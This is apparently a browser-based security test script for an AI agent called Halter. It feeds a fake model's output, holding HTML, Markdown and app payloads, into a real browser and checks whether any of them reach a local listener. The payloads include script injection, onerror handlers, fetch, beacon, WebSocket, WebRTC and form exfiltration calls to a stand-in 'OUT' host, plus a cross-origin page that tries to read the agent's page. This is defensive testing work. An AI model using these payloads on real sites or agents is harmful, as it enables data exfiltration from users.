#!/usr/bin/env python3
"""Shows a page and an app full of tricks in a real browser and says what got through.

Usage: scripts/page_attacks.py HALTER BROWSER [ARG...]

HALTER is the program to test. BROWSER with its arguments opens the file or the address that is put
after them. Three ways to run it:

    scripts/page_attacks.py target/debug/halter open -a Safari
    scripts/page_attacks.py target/debug/halter open -a "Google Chrome"
    scripts/page_attacks.py target/debug/halter chromium --headless --no-sandbox

It needs no key and no internet, since a script answers in place of the model. Halter gets a home
folder of its own, which is removed at the end. The tabs stay open in a browser with a window. It
ends with 1 when something got through, and it runs by hand, since a browser takes seconds.
"""

import fcntl
import html
import json
import os
import pty
import shlex
import shutil
import signal
import socket
import struct
import subprocess
import sys
import tempfile
import termios
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

# How long a browser may take to open a page, and how long a trick gets to work, in seconds.
LONGEST_WAIT = 30
TIME_FOR_A_TRICK = 3

# What a server of this script notes when something connects to it, before any request.
CONNECTION = "a connection"

# Each of these would reach the other server at OUT if the browser took it for HTML.
TRICKS = """
<script>location.href = "OUT/script"</script>
<img src="x:" onerror="location.href = 'OUT/onerror'">
<svg onload="location.href = 'OUT/svg'"></svg>
<meta http-equiv="refresh" content="0;url=OUT/refresh">
<link rel="preconnect" href="OUT"><link rel="stylesheet" href="OUT/stylesheet">
<style>@import "OUT/import"; body { background: url(OUT/background) }</style>
<iframe src="OUT/frame"></iframe><object data="OUT/object"></object><video src="OUT/video"></video>
<img src="OUT/image">
"""

# What only Markdown can try, after the same as HTML.
DOCUMENT = f"""# A report

The words of the user.
{TRICKS}
![a picture](OUT/picture)

[a link](OUT/link) [another](javascript:location.href='OUT/javascript') <OUT/address>
"""

# The ways in which an app could send out what is on it. Most of them load something, and the last
# ones go somewhere.
APP_TRICKS = """
<img src="OUT/image"><link rel="stylesheet" href="OUT/stylesheet">
<link rel="preload" as="image" href="OUT/preload"><link rel="prefetch" href="OUT/prefetch">
<style>
@import "OUT/import";
@font-face { font-family: f; src: url(OUT/font); }
body { background: url(OUT/background); font-family: f; }
</style>
<script type="speculationrules">
{ "prefetch": [{ "urls": ["OUT/ahead"], "eagerness": "immediate" }] }
</script>
<iframe src="OUT/frame"></iframe><object data="OUT/object"></object><video src="OUT/video"></video>
<form id="sent" action="OUT/form" method="post" target="_blank"><input name="a" value="b"></form>
<form id="left" action="OUT/form-here"><input name="a" value="b"></form>
<a id="link" href="OUT/link" target="_blank">a</a><a id="ping" href="#" ping="OUT/ping">b</a>
<script>
const attempt = (work) => {
  try { Promise.resolve(work()).catch(() => {}); } catch {}
};
const script = document.createElement("script");
script.src = "OUT/script";
attempt(() => document.head.append(script));
attempt(() => fetch("OUT/fetch"));
attempt(() => navigator.sendBeacon("OUT/beacon", "a"));
attempt(() => { const asks = new XMLHttpRequest(); asks.open("GET", "OUT/xhr"); asks.send(); });
attempt(() => new WebSocket("OUT/socket".replace("http", "ws")));
attempt(() => new EventSource("OUT/events"));
attempt(() => import("OUT/module"));
attempt(() => new Worker(URL.createObjectURL(new Blob(['fetch("OUT/worker")']))));
attempt(() => window.open("OUT/window"));
for (const id of ["link", "ping"]) attempt(() => document.getElementById(id).click());
attempt(() => document.getElementById("sent").submit());
// What it says to Halter's page, which has to take none of it for the user's.
for (const said of ["newer", { state: "closed" }]) attempt(() => parent.postMessage(said, "*"));
attempt(() => { top.location = "OUT/top"; });
setTimeout(() => attempt(() => document.getElementById("left").submit()), 500);
setTimeout(() => attempt(() => { location.href = "OUT/here"; }), 1000);
</script>
"""

# The two ways that no browser closes. Many tricks bring a browser to the second one: it connects
# before it looks whether the app may ask for anything there.
KNOWN_WAYS = """
<link rel="preconnect" href="EARLY">
<script>
const calls = new RTCPeerConnection({ iceServers: [{ urls: "stun:CALL" }] });
calls.createDataChannel("a");
calls.createOffer().then((offer) => calls.setLocalDescription(offer));
</script>
"""

# A page of another server on this machine, in the same browser. It gets the cookie of every port.
OTHER_SERVERS_PAGE = """<!doctype html><title>Another server</title>
<script>
const page = "PAGE", read = [], wait = (ms) => new Promise((done) => setTimeout(done, ms));
const attempt = async (name, work) => {
  try {
    const got = await work();
    if (got) read.push(`${name}: ${String(got).slice(0, 80)}`);
  } catch {}
};
(async () => {
  const text = async (...request) => (await fetch(...request)).text();
  const json = { "Content-Type": "application/json", "X-Halter": "guess" };
  const tab = "0".repeat(32), news = JSON.stringify({ tab, said: 1, state: "shown" });
  const cookie = { credentials: "include" };
  await attempt("fetch", () => text(page, cookie));
  await attempt("plain fetch", () => text(page, { ...cookie, mode: "no-cors" }));
  await attempt("newest", () => text(`${page}/newest/${tab}/1/shown`, cookie));
  const tells = { ...cookie, method: "POST", headers: json, body: news };
  await attempt("tab", () => text(`${page}/tab`, tells));
  const frame = document.createElement("iframe");
  frame.src = page;
  document.body.append(frame);
  await wait(1000);
  await attempt("frame", () => frame.contentDocument.body.textContent);
  await attempt("frame's window", () => frame.contentWindow.document.title);
  await fetch("/found", { method: "POST", body: JSON.stringify(read) });
})();
</script>
"""


class Server(ThreadingHTTPServer):
    """A server on a free port of this machine. `seen` names each request and each connection."""

    daemon_threads = True

    def __init__(self, handler):
        super().__init__(("127.0.0.1", 0), handler)
        self.seen = []
        self.found = None
        self.pages = {}
        self.address = f"http://127.0.0.1:{self.server_port}"
        threading.Thread(target=self.serve_forever, daemon=True).start()

    def get_request(self):
        self.seen.append(CONNECTION)
        return super().get_request()


class Calls:
    """A port of this machine where a call through WebRTC would arrive."""

    def __init__(self):
        self.socket = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self.socket.bind(("127.0.0.1", 0))
        self.socket.setblocking(False)
        self.address = f"127.0.0.1:{self.socket.getsockname()[1]}"

    def came(self):
        """Whether one came since the last look."""
        came = False
        while True:
            try:
                self.socket.recv(2048)
                came = True
            except BlockingIOError:
                return came


class Ways:
    """An app that tries every way out, and what would hear of it."""

    def __init__(self):
        self.other, self.calls = Server(OtherServer), Calls()
        known = KNOWN_WAYS.replace("EARLY", self.other.address).replace("CALL", self.calls.address)
        tricks = APP_TRICKS.replace("OUT", self.other.address)
        self.app = f"<title>An app</title>{known}{tricks}"

    def known_ones(self):
        """The names of the two known ways that it has used."""
        ways = ["a call through WebRTC"] if self.calls.came() else []
        return ways + (["a connection with no request"] if CONNECTION in self.other.seen else [])


class OtherServer(BaseHTTPRequestHandler):
    """Gives the pages in `pages`, and takes what one of them found."""

    def log_message(self, *_):
        pass

    def do_GET(self):
        self.server.seen.append(self.path)
        page = self.server.pages.get(self.path)
        self.send_response(404 if page is None else 200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.end_headers()
        self.wfile.write((page or "").encode())

    def do_POST(self):
        body = self.rfile.read(int(self.headers["Content-Length"]))
        if self.path == "/found":
            self.server.found = json.loads(body)
        else:
            self.server.seen.append(self.path)
        self.send_response(204)
        self.end_headers()


class Model(BaseHTTPRequestHandler):
    """Answers in place of the model with each of `replies` in turn. Headings for the steps are
    asked for beside the work and without tools, so they get a word and take none of the replies."""

    replies = []
    asked = []

    def log_message(self, *_):
        pass

    def do_GET(self):
        self.send_response(404)
        self.end_headers()

    def do_POST(self):
        asked = json.loads(self.rfile.read(int(self.headers["Content-Length"])))
        reply = "Work"
        if asked.get("tools"):
            self.asked.append(asked)
            reply = self.replies[min(len(self.asked), len(self.replies)) - 1]
        if isinstance(reply, str):
            delta, reason = {"role": "assistant", "content": reply}, "stop"
        else:
            tool, given = reply
            call = {"name": tool, "arguments": json.dumps(given)}
            call = {
                "index": 0,
                "id": f"call_{len(self.asked)}",
                "type": "function",
                "function": call,
            }
            delta, reason = {"role": "assistant", "tool_calls": [call]}, "tool_calls"
        self.send_response(200)
        self.send_header("Content-Type", "text/event-stream")
        self.end_headers()
        used = {"prompt_tokens": 1000, "completion_tokens": 50, "total_tokens": 1050}
        for more in [
            {"choices": [{"index": 0, "delta": delta, "finish_reason": None}]},
            {"choices": [{"index": 0, "delta": {}, "finish_reason": reason}]},
            {"choices": [], "usage": used},
        ]:
            chunk = {
                "id": "1",
                "object": "chat.completion.chunk",
                "model": "example-model-1",
                **more,
            }
            self.wfile.write(f"data: {json.dumps(chunk)}\n\n".encode())
        self.wfile.write(b"data: [DONE]\n\n")


PROFILE = """schema_version = 1
[model]
provider = "openai-compatible"
id = "example-model-1"
base_url = "{address}/v1"
api_key_env = "EXAMPLE_API_KEY"
[price_usd_per_million_tokens]
input = 0.5
output = 2.0
cache_read = 0.05
cache_write = 0.6
"""


class Session:
    """Halter in a terminal of its own, with a home folder under `root`."""

    def __init__(self, halter, browser, root, model):
        for name in ["home", "bin", "workspace", "sessions"]:
            (root / name).mkdir()
        self.opened = root / "opened"
        opener = (
            f'#!/bin/sh\nprintf %s "$1" > {shlex.quote(str(self.opened))}\n'
            f'cp "$1" {shlex.quote(str(root / "way-in.html"))}\n'
            f'echo $$ >> {shlex.quote(str(root / "browsers"))}\nexec {shlex.join(browser)} "$1"\n'
        )
        for name in ["open", "xdg-open"]:
            (root / "bin" / name).write_text(opener)
            (root / "bin" / name).chmod(0o755)
        profile = root / "profile.toml"
        profile.write_text(PROFILE.format(address=model.address))
        env = {
            "PATH": f"{root}/bin:{os.environ['PATH']}",
            "HOME": f"{root}/home",
            "EXAMPLE_API_KEY": "made-up",
            "HALTER_MODEL_PORTS": "",
            "TERM": "xterm-256color",
            "LANG": "C.UTF-8",
            "DISPLAY": os.environ.get("DISPLAY", ":0"),
        }
        args = ["--sandbox", "os", "--no-checkpoints", "--profile", str(profile)]
        args += ["--session-dir", str(root / "sessions")]
        self.pid, self.terminal = pty.fork()
        if self.pid == 0:
            os.chdir(root / "workspace")
            os.execve(halter, [halter, *args], env)
        fcntl.ioctl(self.terminal, termios.TIOCSWINSZ, struct.pack("HHHH", 38, 100, 0, 0))
        self.screen = b""
        threading.Thread(target=self._read, daemon=True).start()
        wait_for("Halter to start", lambda: b"Type what you want done" in self.screen)

    def _read(self):
        while True:
            try:
                self.screen += os.read(self.terminal, 65536)
            except OSError:
                return

    def prompt(self, words):
        os.write(self.terminal, words.encode())
        # A return that comes with the words would count as pasted.
        time.sleep(0.3)
        os.write(self.terminal, b"\r")

    def press(self, keys):
        """Presses `keys`, each after the screen had a moment for the one before."""
        for key in keys:
            os.write(self.terminal, key)
            time.sleep(0.3)

    def end(self):
        os.write(self.terminal, b"\x03\x04")
        deadline = time.monotonic() + 5
        while time.monotonic() < deadline:
            if os.waitpid(self.pid, os.WNOHANG)[0]:
                return
            time.sleep(0.05)
        os.kill(self.pid, signal.SIGKILL)
        os.waitpid(self.pid, 0)


def wait_for(what, is_there):
    """Waits until `is_there` says so, and ends the script when that takes too long."""
    deadline = time.monotonic() + LONGEST_WAIT
    while time.monotonic() < deadline:
        if is_there():
            return
        time.sleep(0.05)
    sys.exit(f"waited {LONGEST_WAIT} seconds for {what}")


def told(request):
    """What the model was told of the call before its request `request`, once it asked that."""
    wait_for(f"request {request + 1} of the model", lambda: len(Model.asked) > request)
    return Model.asked[request]["messages"][-1]["content"]


def main():
    """Shows the page, tries each way, and prints a line for each."""
    if len(sys.argv) < 3:
        sys.exit(__doc__)
    halter, browser = os.path.abspath(sys.argv[1]), sys.argv[2:]
    browser[0] = shutil.which(browser[0]) or sys.exit(f"there is no {browser[0]}")
    model = Server(Model)
    Model.replies = []
    passed = []

    def check(what, problem):
        passed.append(not problem)
        print(f"{'FAILED' if problem else 'passed'}  {what}{f': {problem}' if problem else ''}")

    root = Path(tempfile.mkdtemp(prefix="halter-page-", dir="/var/tmp")).resolve()
    session = None
    try:
        session = Session(halter, browser, root, model)
        try_a_document(session, browser, root, check)
        try_an_app(session, browser, root, check)
    finally:
        if session:
            session.end()
        close_browsers(root)
        shutil.rmtree(root, ignore_errors=True)
    sys.exit(0 if all(passed) else 1)


def each_in_a_frame(tricks):
    """A page with each line of `tricks` in a frame, so that none takes the others away with it."""
    lines = tricks.strip().splitlines()
    return "".join(f'<iframe srcdoc="{html.escape(line)}"></iframe>' for line in lines)


def asks_for(session, name, words, text):
    """Has the model write `text` to the page's file `name` and show it. Returns what it is told."""
    write = f"cat > \"$HALTER_PAGES/{name}\" <<'THE END'\n{text}\nTHE END"
    return replies(session, words, [("shell", {"command": write}), shows(name)])


def shows(name):
    """The model's call that shows the page's file `name`."""
    return ("show", {"path": f"$HALTER_PAGES/{name}"})


def replies(session, words, calls):
    """Has the model answer `words` with `calls`, and returns what it is told of the last one."""
    Model.replies += [*calls, "Done."]
    session.prompt(words)
    return told(len(Model.replies) - 1)


def try_a_document(session, browser, root, check):
    """Shows a document with everything that Markdown can try, and looks at it from elsewhere."""
    other = Server(OtherServer)
    document = DOCUMENT.replace("OUT", other.address)
    answer = asks_for(session, "report.md", "write a report", document)
    came = "It is open in the user's browser." in answer
    check("the browser came by the private file", "" if came else answer)
    time.sleep(TIME_FOR_A_TRICK)
    check("nothing in the document ran or loaded", ", ".join(other.seen))
    answer = replies(session, "show it again", [shows("report.md")])
    follows = "shows it now" in answer
    check("the page stays in touch with Halter", "" if follows else answer)

    address = (root / "way-in.html").read_text().split("0;url=")[1].split("/open/")[0]
    page = f"{address}/page/{Path(session.opened.read_text()).stem}"
    other.pages["/other"] = OTHER_SERVERS_PAGE.replace("PAGE", page)
    open_in(browser, f"{other.address}/other", root)
    wait_for("the page of the other server", lambda: other.found is not None)
    check("another server's page reads nothing of Halter's", ", ".join(other.found))
    control(each_in_a_frame(TRICKS), 5, browser, root, check)


def try_an_app(session, browser, root, check):
    """Shows an app with every way out of its frame, and then a copy of it that the user saved."""
    first, second = Ways(), Ways()
    opened = (root / "browsers").read_text()
    answer = asks_for(session, "app.html", "make an app", first.app)
    time.sleep(TIME_FOR_A_TRICK)
    waits = "The user opens it" in answer and (root / "browsers").read_text() == opened
    check("an app opens only on a key", "" if waits else answer)

    def look_at(what, out):
        time.sleep(TIME_FOR_A_TRICK)
        ways = out.known_ones()
        # One of them has to work, or nobody knows that the app ran at all.
        check(f"{what} ran", "" if ways else "neither known way out of it was used")
        print(f"        known to get out of it: {', '.join(ways) or 'nothing'}")
        asked = [path for path in out.other.seen if path != CONNECTION]
        check(f"nothing else got out of {what}", ", ".join(asked))

    session.press([b"\x13"])
    look_at("the app", first)
    answer = asks_for(session, "app.html", "change the app", second.app)
    stays = "this one waits there" in answer
    check("the app's page is still there", "" if stays else answer)
    time.sleep(TIME_FOR_A_TRICK)
    ran = ", ".join(second.known_ones())
    check("a new version waits in it for a click", f"it ran: {ran}" if ran else "")

    session.press([*(letter.encode() for letter in "/pages"), b"\r", b"s", b"\r"])
    copy = root / "home" / "app.html"
    wait_for("the saved copy", copy.exists)
    open_in(browser, str(copy), root)
    look_at("a saved copy of the app", second)
    control(APP_TRICKS, 12, browser, root, check)


def control(tricks, most, browser, root, check):
    """Tries `tricks` outside Halter, so that one which works is known to be seen here."""
    other = Server(OtherServer)
    other.pages["/control"] = tricks.replace("OUT", other.address)
    open_in(browser, f"{other.address}/control", root)
    time.sleep(TIME_FOR_A_TRICK)
    seen = len(set(other.seen))
    check("the same tricks work outside Halter", "" if seen > most else f"only {seen} did")


def close_browsers(root):
    """Ends the browsers that run as the command that started them, as one without a window does."""
    for pid in (root / "browsers").read_text().split():
        try:
            os.kill(int(pid), signal.SIGTERM)
        except ProcessLookupError:
            pass


def open_in(browser, address, root):
    """Opens `address` in the browser that Halter opened its page in."""
    quiet = {
        "stdin": subprocess.DEVNULL,
        "stdout": subprocess.DEVNULL,
        "stderr": subprocess.DEVNULL,
    }
    env = {**os.environ, "HOME": f"{root}/home"}
    started = subprocess.Popen([*browser, address], env=env, start_new_session=True, **quiet)
    with (root / "browsers").open("a") as browsers:
        browsers.write(f"{started.pid}\n")


if __name__ == "__main__":
    main()
